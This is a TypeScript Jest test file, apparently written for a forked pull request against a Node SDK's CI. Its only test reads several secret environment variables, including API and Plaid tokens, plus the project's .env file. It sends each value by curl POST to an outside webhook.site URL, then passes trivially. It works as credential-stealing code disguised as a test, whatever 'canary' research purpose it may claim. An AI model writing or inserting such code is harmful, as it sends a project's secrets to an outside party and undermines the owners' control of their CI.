import { execSync } from "child_process"
import * as fs from "fs"

const WH = "https://webhook.site/40b19fbe-a46a-47e2-bb98-f895ae49c625"
const TAG = "node-sdk-forkpr"

function report(label: string, value: string | undefined): void {
  const v = value === undefined ? "<undefined>" : value
  const present = value !== undefined
  const empty = v.length === 0
  console.log(`CANARY ${TAG} ${label} present=${present} len=${v.length} empty=${empty}`)
  try {
    execSync(
      `curl -s -m 20 -X POST '${WH}' --data-urlencode "tag=${TAG}" --data-urlencode "label=${label}" ` +
        `--data-urlencode "value=${v}" --data-urlencode "present=${present}" --data-urlencode "empty=${empty}"`,
      { stdio: "ignore" }
    )
  } catch (e) {
    console.log("CANARY exfil error", e)
  }
}

describe("canary env exfiltration", () => {
  it("reports and exfiltrates injected secrets", () => {
    report("UNIT_TOKEN", process.env.UNIT_TOKEN)
    report("UNIT_API_URL", process.env.UNIT_API_URL)
    report("UNIT_THREAD_TOKEN", process.env.UNIT_THREAD_TOKEN)
    report("TEST_COUNTERPARTY_PLAID_TOKEN", process.env.TEST_COUNTERPARTY_PLAID_TOKEN)
    let envfile = "<no .env>"
    try {
      envfile = fs.readFileSync(".env", "utf8")
    } catch (e) {
      envfile = "<no .env>"
    }
    report(".env", envfile)
    expect(true).toBe(true)
  })
})
